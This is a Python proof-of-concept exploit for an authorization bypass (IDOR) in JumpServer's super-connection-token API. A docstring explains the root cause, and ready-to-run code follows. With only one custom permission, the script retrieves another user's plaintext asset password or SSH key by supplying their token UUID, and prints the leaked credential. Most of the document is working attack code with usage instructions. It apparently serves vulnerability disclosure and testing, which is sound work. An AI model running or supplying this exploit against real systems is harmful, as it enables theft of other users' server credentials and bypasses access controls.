#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
JumpServer — SuperConnectionTokenViewSet cross-user/cross-org IDOR: a low-privilege user
holding only `authentication.view_superconnectiontokensecret` reads the PLAINTEXT secret
(password / SSH key) of ANY other user's ConnectionToken by supplying its UUID.

CWE-639 (Authorization Bypass Through User-Controlled Key / IDOR) + CWE-522.

Dynamically verified on official jumpserver/jms_all:v4.10.16: a non-superuser, non-owner
holding only that single permission POSTed a victim token UUID and received the victim
asset account's plaintext secret in the response.

ROOT CAUSE
SuperConnectionTokenViewSet.get_queryset() returns .none(), but get_object() and the
actions (get_secret_detail/check/renewal/get_applet_info/get_virtual_app_info) call
get_object_or_404(ConnectionToken, pk=pk) with NO requester ownership or org filter
(apps/authentication/api/connection_token.py). Authorization is only the method-level RBAC
perm; object-level ownership is never checked. The perm
`authentication.view_superconnectiontokensecret` can be granted alone via a custom role.

AUTH: AccessKey (HTTP Signature) of the low-priv attacker.

DEPENDENCY:  pip install requests drf-httpsig

USAGE:
    python3 poc_07_superconnectiontoken_idor.py http://<target> \
        --key <attacker_access_key_id> --secret <attacker_access_key_secret> \
        --token <victim_connection_token_uuid>
"""
import argparse
import datetime
import json

import requests
from httpsig.requests_auth import HTTPSignatureAuth

requests.packages.urllib3.disable_warnings()


def auth(key, secret):
    return HTTPSignatureAuth(key_id=key, secret=secret, algorithm="hmac-sha256",
                             headers=["(request-target)", "accept", "date"])


def headers(org):
    return {"Accept": "application/json", "X-JMS-ORG": org, "Content-Type": "application/json",
            "Date": datetime.datetime.utcnow().strftime("%a, %d %b %Y %H:%M:%S GMT")}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("base_url")
    ap.add_argument("--key", required=True)
    ap.add_argument("--secret", required=True)
    ap.add_argument("--token", required=True, help="victim ConnectionToken UUID")
    ap.add_argument("--org", default="00000000-0000-0000-0000-000000000002")
    args = ap.parse_args()
    B = args.base_url.rstrip("/")
    s = requests.Session(); s.verify = False

    prof = s.get(B + "/api/v1/users/profile/", auth=auth(args.key, args.secret),
                 headers=headers(args.org), timeout=15).json()
    print("[*] acting as %r  is_superuser=%s (NOT the token owner)"
          % (prof.get("username"), prof.get("is_superuser")))

    body = {"id": args.token}
    r = s.post(B + "/api/v1/authentication/super-connection-token/secret/",
               data=json.dumps(body), auth=auth(args.key, args.secret),
               headers=headers(args.org), timeout=15)
    print("[*] POST /api/v1/authentication/super-connection-token/secret/ id=%s -> %s"
          % (args.token, r.status_code))
    if r.status_code != 200:
        print("[-] not 200: %s" % r.text[:300]); return
    data = r.json()
    account = data.get("account", {})
    secret = account.get("secret")
    print("[+] LEAKED victim account: username=%r  secret=%r"
          % (account.get("username"), secret))
    if secret:
        print("[+] IDOR CONFIRMED: read another user's ConnectionToken plaintext credential "
              "with only view_superconnectiontokensecret.")


if __name__ == "__main__":
    main()
